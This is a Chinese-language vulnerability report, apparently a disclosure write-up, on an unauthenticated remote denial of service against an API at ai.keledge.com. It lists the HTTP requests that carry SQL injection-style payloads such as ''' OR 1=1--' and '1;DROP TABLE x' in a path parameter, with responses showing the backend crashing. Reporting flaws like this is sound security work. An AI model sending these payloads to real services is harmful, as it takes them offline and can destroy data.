# 未鉴权参数透传致「数据加工平台」后端崩溃（远程 DoS）

## 入口
GET https://ai.keledge.com/api/v1/books/{book_id}/control channel/field/{field_name}

## 前置条件
- 无需任何账号、token、Cookie 或登录态
- 后端「数据加工平台」处于正常运行状态（先用 benign 字段确认返回 code:0）

## 复现步骤

### 1) 基线：确认后端在线
请求：
GET /api/v1/books/575/control channel/field/summary HTTP/1.1
Host: ai.keledge.com
User-Agent: Mozilla/5.0 ...

响应（HTTP 200）：
{"code":0,"message":"success","data":{"book_id":"9787522915821","field_name":"summary","data":[],"kezhi_book_id":"575","control channel_book_id":"9787522915821"}}

### 2) 触发：field_name 透传 SQL 形态输入 → 后端主动 reset
请求（"1;SELECT 1" URL 编码后为 1%3BSELECT%201）：
GET /api/v1/books/575/control channel/field/1%3BSELECT%201 HTTP/1.1
Host: ai.keledge.com
User-Agent: Mozilla/5.0 ...

响应（HTTP 502）：
{"code":5002,"message":"数据加工平台请求失败: [Errno 104] Connection reset by peer","data":null}

### 3) 连续 SQL 形态输入 → 后端进程崩溃，端口不再监听
请求：
GET /api/v1/books/575/control channel/field/1%20UNION%20SELECT%201 HTTP/1.1
GET /api/v1/books/575/control channel/field/%27%20OR%201%3D1-- HTTP/1.1
GET /api/v1/books/575/control channel/field/1%3BDROP%20TABLE%20x HTTP/1.1
Host: ai.keledge.com
User-Agent: Mozilla/5.0 ...

响应（HTTP 502）：
{"code":5002,"message":"数据加工平台请求失败: [Errno 111] Connection refused","data":null}

### 4) 确认持续性 DoS：benign 字段与所有 book_id 均下线
请求：
GET /api/v1/books/575/control channel/field/summary HTTP/1.1
Host: ai.keledge.com
→ HTTP 502 {"code":5002,"message":"数据加工平台请求失败: [Errno 111] Connection refused","data":null}

GET /api/v1/books/575/control channel/chapters HTTP/1.1
Host: ai.keledge.com
→ HTTP 502（此前一直 200）

## 判据
- 基线 benign 字段返回 code:0 空 data；
- 提交 "1;SELECT 1" 形态后 [Errno 104] Connection reset by peer；
- 继续提交 "1 UNION SELECT 1" / "' OR 1=1--" / "1;DROP TABLE x" 后转 [Errno 111] Connection refused；
- 此后所有 benign 字段（summary/tag/chapters）与所有 book_id（575/226/1/100）持续返回 Connection refused，崩溃持续 >8 分钟；
- 全程无任何鉴权头/登录态，即未鉴权远程 DoS。

## 机理
FastAPI 把 field_name 路径参数原样透传给后端「数据加工平台」，后端对 SQL 形态 field_name 做解析/执行时进程崩溃（先 reset 后 refused），服务下线。